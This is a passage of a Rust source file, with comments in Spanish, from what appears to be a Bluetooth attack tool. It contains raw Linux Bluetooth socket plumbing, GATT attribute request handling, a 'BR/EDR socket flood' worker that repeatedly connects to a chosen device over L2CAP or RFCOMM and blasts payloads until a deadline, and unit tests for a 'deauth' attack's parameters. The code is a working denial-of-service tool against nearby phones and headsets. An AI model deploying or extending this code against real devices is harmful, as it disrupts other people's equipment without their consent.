            if properties & 0x0C != 0 {
                handles.push(value_handle);
            }
        }
        if !found || last_handle == u16::MAX {
            break;
        }
        let next = last_handle.saturating_add(1);
        if next <= start {
            break;
        }
        start = next;
    }
    handles.sort_unstable();
    handles.dedup();
    Ok(handles)
}

#[cfg(target_os = "linux")]
fn att_request(socket: i32, packet: &[u8]) -> Result<Vec<u8>, String> {
    send_all(socket, packet)?;
    for _ in 0..8 {
        let mut opcode = [0u8; 1];
        recv_exact(socket, &mut opcode)?;
        let opcode = opcode[0];

        // Notificaciones (0x1B) e indicaciones (0x1D): saltar PDU completo.
        // 0x1E es Handle Value Confirmation (no se salta).
        if opcode == 0x1B || opcode == 0x1D {
            drain_att_pdu(socket)?;
            continue;
        }

        let mut response = vec![opcode];
        match opcode {
            0x01 => {
                // Error Response: req_opcode(1) + handle(2) + error_code(1)
                let mut rest = [0u8; 4];
                recv_exact(socket, &mut rest)?;
                response.extend_from_slice(&rest);
            }
            0x03 => {
                // Exchange MTU Response: server_mtu(2)
                let mut rest = [0u8; 2];
                recv_exact(socket, &mut rest)?;
                response.extend_from_slice(&rest);
            }
            0x09 | 0x11 | 0x1F => {
                // Read By Type / Read By Group Type Response: entry_len(1) + data
                let mut len_byte = [0u8; 1];
                recv_exact(socket, &mut len_byte)?;
                let entry_len = len_byte[0] as usize;
                response.push(len_byte[0]);
                if entry_len == 0 {
                    return Err("ATT respuesta invalida".to_string());
                }
                // Leer al menos una entrada completa. En Linux el PDU L2CAP suele
                // llegar completo; completamos si el primer recv fue corto.
                let mut data = Vec::new();
                let mut chunk = [0u8; 517];
                // Primer bloque: debe traer al menos 1 byte para no bloquear infinito.
                let first = recv_some(socket, &mut chunk, 1)?;
                data.extend_from_slice(&chunk[..first]);
                // Drenar lo ya disponible del mismo PDU.
                loop {
                    let mut extra = [0u8; 256];
                    match recv_available(socket, &mut extra) {
                        Ok(0) => break,
                        Ok(n) => {
                            data.extend_from_slice(&extra[..n]);
                            if data.len() >= 512 {
                                break;
                            }
                        }
                        Err(_) => break,
                    }
                }
                // Completar ultima entrada parcial si hace falta.
                while data.len() < entry_len || (data.len() % entry_len) != 0 {
                    let need = if data.len() < entry_len {
                        entry_len - data.len()
                    } else {
                        entry_len - (data.len() % entry_len)
                    };
                    if need == 0 || data.len() > 512 {
                        break;
                    }
                    let mut tail = vec![0u8; need];
                    recv_exact(socket, &mut tail)?;
                    data.extend_from_slice(&tail);
                }
                response.extend_from_slice(&data);
            }
            _ => {
                // Respuesta generica: leer el resto del PDU disponible.
                // En L2CAP stream no hay delimitador; usamos un recv con timeout.
                let mut chunk = [0u8; 517];
                let read = recv_some(socket, &mut chunk, 1)?;
                if read > 0 {
                    response.extend_from_slice(&chunk[..read]);
                    // Intentar drenar bytes restantes del mismo PDU sin bloquear largo.
                    loop {
                        if response.len() >= 517 {
                            break;
                        }
                        let mut extra = [0u8; 256];
                        match recv_available(socket, &mut extra) {
                            Ok(0) => break,
                            Ok(n) => response.extend_from_slice(&extra[..n]),
                            Err(_) => break,
                        }
                    }
                }
            }
        }
        return Ok(response);
    }
    Err("ATT sin respuesta".to_string())
}

#[cfg(target_os = "linux")]
fn drain_att_pdu(socket: i32) -> Result<(), String> {
    // Para notificacion/indicacion el cuerpo es variable; drenamos lo disponible.
    // Usamos un buffer generoso y un recv no bloqueante para no comer el siguiente PDU.
    let mut buf = [0u8; 517];
    let _ = recv_some(socket, &mut buf, 1)?;
    loop {
        let mut extra = [0u8; 256];
        match recv_available(socket, &mut extra) {
            Ok(0) => break,
            Ok(_) => continue,
            Err(_) => break,
        }
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// BR/EDR socket flood
// ---------------------------------------------------------------------------

fn bredr_worker(
    context: &JobContext,
    worker_id: u32,
    address: [u8; 6],
    protocol: &str,
    port: u16,
    packet_size: u32,
    deadline: Instant,
) {
    let payload = vec![0x01u8; packet_size as usize];
    while !context.cancelled() && Instant::now() < deadline {
        match bredr_attempt(address, protocol, port, &payload) {
            Ok(sent) => context.event(format!("H{worker_id}: {sent}B enviados")),
            Err(error) => context.event(format!("H{worker_id}: {error}")),
        }
        sleep_ms(250);
    }
}

#[cfg(target_os = "linux")]
fn bredr_attempt(
    address: [u8; 6],
    protocol: &str,
    port: u16,
    payload: &[u8],
) -> Result<usize, String> {
    if protocol == "L2CAP" {
        let socket_address = SockaddrL2 {
            family: AF_BLUETOOTH as u16,
            psm: port.to_le(),
            bdaddr: address,
            cid: 0,
            bdaddr_type: 0,
        };
        let socket = connect_socket(
            BTPROTO_L2CAP,
            &socket_address as *const _ as *const libc::sockaddr,
            std::mem::size_of::<SockaddrL2>() as u32,
            2000,
        )?;
        send_all(socket.0, payload)?;
        Ok(payload.len())
    } else {
        let socket_address = SockaddrRc {
            family: AF_BLUETOOTH as u16,
            bdaddr: address,
            channel: port as u8,
        };
        let socket = connect_socket(
            BTPROTO_RFCOMM,
            &socket_address as *const _ as *const libc::sockaddr,
            std::mem::size_of::<SockaddrRc>() as u32,
            2000,
        )?;
        send_all(socket.0, payload)?;
        Ok(payload.len())
    }
}

#[cfg(not(target_os = "linux"))]
fn bredr_attempt(
    _address: [u8; 6],
    _protocol: &str,
    _port: u16,
    _payload: &[u8],
) -> Result<usize, String> {
    Err("BR/EDR no disponible".to_string())
}

// ---------------------------------------------------------------------------
// Linux Bluetooth sockets
// ---------------------------------------------------------------------------

#[cfg(target_os = "linux")]
const AF_BLUETOOTH: libc::c_int = 31;
#[cfg(target_os = "linux")]
const BTPROTO_L2CAP: libc::c_int = 0;
#[cfg(target_os = "linux")]
const BTPROTO_RFCOMM: libc::c_int = 3;
#[cfg(target_os = "linux")]
const ATT_CID: u16 = 4;

#[cfg(target_os = "linux")]
#[repr(C)]
struct SockaddrL2 {
    family: u16,
    psm: u16,
    bdaddr: [u8; 6],
    cid: u16,
    bdaddr_type: u8,
}

#[cfg(target_os = "linux")]
#[repr(C)]
struct SockaddrRc {
    family: u16,
    bdaddr: [u8; 6],
    channel: u8,
}

#[cfg(target_os = "linux")]
struct Fd(libc::c_int);

#[cfg(target_os = "linux")]
impl Drop for Fd {
    fn drop(&mut self) {
        unsafe {
            libc::close(self.0);
        }
    }
}

#[cfg(target_os = "linux")]
fn connect_socket(
    protocol: libc::c_int,
    address: *const libc::sockaddr,
    address_length: u32,
    timeout_ms: i32,
) -> Result<Fd, String> {
    let raw = unsafe { libc::socket(AF_BLUETOOTH, libc::SOCK_STREAM, protocol) };
    if raw < 0 {
        return Err(format!("socket: {}", std::io::Error::last_os_error()));
    }
    let socket = Fd(raw);
    set_nonblocking(socket.0, true)?;
    let result = unsafe { libc::connect(socket.0, address, address_length) };
    if result != 0 {
        let error = std::io::Error::last_os_error();
        if error.raw_os_error() != Some(libc::EINPROGRESS) {
            return Err(format!("connect: {error}"));
        }
        let mut descriptor = libc::pollfd {
            fd: socket.0,
            events: libc::POLLOUT,
            revents: 0,
        };
        let ready = unsafe { libc::poll(&mut descriptor, 1, timeout_ms) };
        if ready <= 0 {
            return Err("connect: tiempo agotado".to_string());
        }
        let mut code: libc::c_int = 0;
        let mut length = std::mem::size_of::<libc::c_int>() as libc::socklen_t;
        let ok = unsafe {
            libc::getsockopt(
                socket.0,
                libc::SOL_SOCKET,
                libc::SO_ERROR,
                &mut code as *mut _ as *mut libc::c_void,
                &mut length,
            )
        };
        if ok != 0 || code != 0 {
            let error = if code != 0 {
                std::io::Error::from_raw_os_error(code)
            } else {
                std::io::Error::last_os_error()
            };
            return Err(format!("connect: {error}"));
        }
    }
    set_nonblocking(socket.0, false)?;
    set_socket_timeout(socket.0, timeout_ms)?;
    Ok(socket)
}

#[cfg(target_os = "linux")]
fn set_nonblocking(socket: libc::c_int, enabled: bool) -> Result<(), String> {
    let flags = unsafe { libc::fcntl(socket, libc::F_GETFL) };
    if flags < 0 {
        return Err(format!("fcntl: {}", std::io::Error::last_os_error()));
    }
    let flags = if enabled {
        flags | libc::O_NONBLOCK
    } else {
        flags & !libc::O_NONBLOCK
    };
    if unsafe { libc::fcntl(socket, libc::F_SETFL, flags) } < 0 {
        return Err(format!("fcntl: {}", std::io::Error::last_os_error()));
    }
    Ok(())
}

#[cfg(target_os = "linux")]
fn set_socket_timeout(socket: libc::c_int, timeout_ms: i32) -> Result<(), String> {
    let timeout = libc::timeval {
        tv_sec: (timeout_ms / 1000) as libc::time_t,
        tv_usec: ((timeout_ms % 1000) * 1000) as libc::suseconds_t,
    };
    for option in [libc::SO_RCVTIMEO, libc::SO_SNDTIMEO] {
        let ok = unsafe {
            libc::setsockopt(
                socket,
                libc::SOL_SOCKET,
                option,
                &timeout as *const _ as *const libc::c_void,
                std::mem::size_of::<libc::timeval>() as libc::socklen_t,
            )
        };
        if ok != 0 {
            return Err(format!("setsockopt: {}", std::io::Error::last_os_error()));
        }
    }
    Ok(())
}

#[cfg(target_os = "linux")]
fn send_all(socket: libc::c_int, data: &[u8]) -> Result<(), String> {
    let mut offset = 0;
    while offset < data.len() {
        let written = unsafe {
            libc::send(
                socket,
                data[offset..].as_ptr() as *const libc::c_void,
                data.len() - offset,
                0,
            )
        };
        if written <= 0 {
            return Err(format!("send: {}", std::io::Error::last_os_error()));
        }
        offset += written as usize;
    }
    Ok(())
}

#[cfg(target_os = "linux")]
fn recv_exact(socket: libc::c_int, buffer: &mut [u8]) -> Result<(), String> {
    let mut offset = 0;
    while offset < buffer.len() {
        let read = unsafe {
            libc::recv(
                socket,
                buffer[offset..].as_mut_ptr() as *mut libc::c_void,
                buffer.len() - offset,
                0,
            )
        };
        if read <= 0 {
            return Err(format!("recv: {}", std::io::Error::last_os_error()));
        }
        offset += read as usize;
    }
    Ok(())
}

#[cfg(target_os = "linux")]
fn recv_some(socket: libc::c_int, buffer: &mut [u8], min_bytes: usize) -> Result<usize, String> {
    let mut offset = 0;
    while offset < min_bytes {
        let read = unsafe {
            libc::recv(
                socket,
                buffer[offset..].as_mut_ptr() as *mut libc::c_void,
                buffer.len() - offset,
                0,
            )
        };
        if read <= 0 {
            return Err(format!("recv: {}", std::io::Error::last_os_error()));
        }
        offset += read as usize;
    }
    Ok(offset)
}

#[cfg(target_os = "linux")]
fn recv_available(socket: libc::c_int, buffer: &mut [u8]) -> Result<usize, String> {
    let read = unsafe {
        libc::recv(
            socket,
            buffer.as_mut_ptr() as *mut libc::c_void,
            buffer.len(),
            libc::MSG_DONTWAIT,
        )
    };
    if read < 0 {
        let err = std::io::Error::last_os_error();
        if err.raw_os_error() == Some(libc::EAGAIN) || err.raw_os_error() == Some(libc::EWOULDBLOCK)
        {
            return Ok(0);
        }
        return Err(format!("recv: {err}"));
    }
    Ok(read as usize)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn scan_parser_handles_bluetoothctl_and_hcitool() {
        let output = "[NEW] Device FC:FC:48:11:22:33 Phone\n\
                      [NEW] Device AA:BB:CC:DD:EE:FF\n\
                      \t11:22:33:44:55:66\tHeadset\n";
        let devices = parse_scan_output(output, "BLE");
        assert_eq!(devices.len(), 3);
        assert_eq!(devices[0].address, "FC:FC:48:11:22:33");
        assert_eq!(devices[0].name, "Phone");
        assert_eq!(devices[1].name, "DESCONOCIDO");
        assert_eq!(devices[2].name, "Headset");
    }

    #[test]
    fn info_parser_extracts_services() {
        let output = "Device FC:FC:48:11:22:33 (public)\n\
                      \tName: Phone\n\
                      \tUUID: Generic Access Profile    (00001800-0000-1000-8000-00805f9b34fb)\n\
                      \tUUID: Battery Service           (0000180f-0000-1000-8000-00805f9b34fb)\n";
        let services = parse_info_services(output);
        assert_eq!(services.len(), 2);
        assert_eq!(services[1].name, "Battery Service");
        assert!(services[0].uuid.contains("1800"));
    }

    #[test]
    fn sdptool_parser_extracts_rfcomm_channel() {
        let output = "Service Name: Serial Port\n\
                      Service RecHandle: 0x10000\n\
                      Protocol Descriptor List:\n\
                      \"RFCOMM\"\n\
                      Channel: 3\n\
                      \n\
                      Service Name: Hands-Free\n\
                      Protocol Descriptor List:\n\
                      \"L2CAP\"\n\
                      PSM: 0x1001\n";
        let services = parse_sdptool_output(output);
        assert_eq!(services.len(), 2);
        assert_eq!(services[0].name, "Serial Port");
        assert_eq!(services[0].protocol, "RFCOMM");
        assert_eq!(services[0].port, 3);
        assert_eq!(services[1].port, 0x1001);
    }

    #[test]
    fn deauth_parameters_are_bounded() {
        assert!(
            validate_deauth_parameters("FC:FC:48:11:22:33", Mode::Ble, "GATT", 0, 512, 2, 30)
                .is_ok()
        );
        assert!(validate_deauth_parameters(
            "FC:FC:48:11:22:33",
            Mode::Ble,
            "RFCOMM",
            1,
            512,
            2,
            30
        )
        .is_err());
        assert!(validate_deauth_parameters("not-a-mac", Mode::Ble, "GATT", 0, 512, 2, 30).is_err());
        assert!(validate_deauth_parameters(
            "FC:FC:48:11:22:33",
            Mode::Bredr,
            "RFCOMM",
            30,
            512,
            2,
            30
        )
        .is_ok());
        assert!(validate_deauth_parameters(
            "FC:FC:48:11:22:33",
            Mode::Bredr,
            "RFCOMM",
            31,
            512,
            2,
            30
        )
        .is_err());
        assert!(validate_deauth_parameters(
            "FC:FC:48:11:22:33",
            Mode::Bredr,
            "L2CAP",
            0x1001,
            512,
            2,
            30
        )
        .is_ok());
        assert!(validate_deauth_parameters(
            "FC:FC:48:11:22:33",
            Mode::Bredr,
            "L2CAP",
            0x1000,
            512,
            2,
            30
        )
        .is_err());
        assert!(validate_deauth_parameters(
            "FC:FC:48:11:22:33",
            Mode::Ble,
            "RFCOMM",
            1,
            512,
            3,
            30
        )
        .is_err());
        assert!(validate_deauth_parameters(
            "FC:FC:48:11:22:33",
            Mode::Ble,
            "RFCOMM",
            1,
            512,
            2,
            999
        )
        .is_err());
    }

    #[test]
    fn build_write_command_encodes_opcode_handle_and_payload() {
        let packet = build_write_command(0x000F, &[0xAA, 0xBB, 0xCC]);
        assert_eq!(packet, vec![0x52, 0x0F, 0x00, 0xAA, 0xBB, 0xCC]);
    }

    #[test]
    fn negotiated_mtu_clamps_and_picks_min() {
        assert_eq!(negotiated_mtu(247, 185), 185);
        assert_eq!(negotiated_mtu(247, 10), 23);
        assert_eq!(negotiated_mtu(900, 900), 517);
        assert_eq!(negotiated_mtu(23, 23), 23);
    }

    #[test]
    fn scan_parser_ignores_property_lines_and_keeps_name() {
        let output = "[NEW] Device FC:FC:48:11:22:33 Phone\n\
                      \tRSSI: -55\n\
                      \tUUID: 00001800-0000-1000-8000-00805f9b34fb\n\
                      [CHG] Device FC:FC:48:11:22:33 Name: Phone\n";
        let devices = parse_scan_output(output, "BLE");
        assert_eq!(devices.len(), 1);
        assert_eq!(devices[0].name, "Phone");
    }

    #[test]
    fn port_mapping_matches_the_python_engine() {
        assert_eq!(port_for_protocol("RFCOMM"), 1);
        assert_eq!(port_for_protocol("L2CAP"), 0x1001);
    }
}
